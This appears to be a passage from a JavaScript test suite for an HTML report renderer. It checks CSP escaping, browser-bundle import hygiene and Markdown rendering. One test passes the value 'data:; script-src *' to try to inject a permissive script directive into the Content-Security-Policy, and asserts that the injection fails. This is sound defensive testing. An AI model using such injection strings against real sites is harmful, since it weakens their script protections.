    renderSiteResearchHtml(research, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );

  // Directive injection attempt in cspImgSrc cannot break out into new CSP directives
  const injected = exportTeardownHtml(td, { cspImgSrc: "data:; script-src *" });
  assert.equal(injected.includes("script-src *"), false);
  assert.equal(injected.includes(expectedDefaultMeta), true);
});

test("browser entry dist/index.js is browser-safe with zero ssr or node:* imports", () => {
  const distDir = resolve(dirname(fileURLToPath(import.meta.url)), "../dist");
  const indexPath = resolve(distDir, "index.js");
  const indexSource = readFileSync(indexPath, "utf8");

  assert.equal(indexSource.includes("./ssr.js"), false);
  assert.equal(indexSource.includes("node:fs"), false);
  assert.equal("exportTeardownHtml" in browserEntry, false);
  assert.equal("renderTeardownToHtml" in browserEntry, false);

  // Recursively walk all local JS modules reachable from dist/index.js
  const visited = new Set();
  const stack = [indexPath];
  const specifierRe = /(?:from|import)\s+["']([^"']+)["']/g;

  while (stack.length > 0) {
    const file = stack.pop();
    if (visited.has(file)) continue;
    visited.add(file);
    const code = readFileSync(file, "utf8");
    for (const match of code.matchAll(specifierRe)) {
      const spec = match[1];
      assert.equal(spec.startsWith("node:"), false, `Unexpected Node import ${spec} in ${file}`);
      assert.notEqual(spec, "react-dom/server", `Unexpected react-dom/server import in ${file}`);
      assert.equal(spec.endsWith("/ssr.js") || spec === "./ssr.js", false, `Unexpected ssr import in ${file}`);
      if (spec.startsWith(".")) {
        stack.push(resolve(dirname(file), spec));
      }
    }
  }
  assert.ok(visited.size > 10, "should have traversed browser entry module graph");
});

test("rendered Markdown never leaks react-markdown node props onto DOM elements", () => {
  const td = {
    id: "md-props-1",
    site: "acme-tools.example",
    title: "Markdown Node Prop Check",
    chapters: [
      {
        key: "overview",
        title: "Formatting",
        sections: [
          {
            heading: "All Markdown Elements",
            body: [
              "# Heading 1",
              "## Heading 2",
              "### Heading 3",
              "#### Heading 4",
              "",
              "Paragraph with **bold**, *italic*, [external](https://safe.example/doc), and [anchor](#section-1).",
              "",
              "> Quoted insight with **emphasis**.",
              "",
              "- List item one",
              "- List item two",
              "",
              "| Metric | Value |",
              "| --- | ---: |",
              "| Visits | 1.45M |",
              "",
              "```js",
              "console.log('ok');",
              "```",
            ].join("\n"),
          },
        ],
      },
    ],
  };

  const html = renderTeardownToHtml(td);
  assert.equal(html.includes('node="[object Object]"'), false);
  assert.equal(/\snode=/.test(html), false);
  assert.match(html, /href="https:\/\/safe\.example\/doc"/);
  assert.match(html, /href="#section-1"/);
  assert.match(html, /mt-code-wrap/);
  assert.match(html, /<blockquote>/);
  assert.match(html, /<table>/);
});
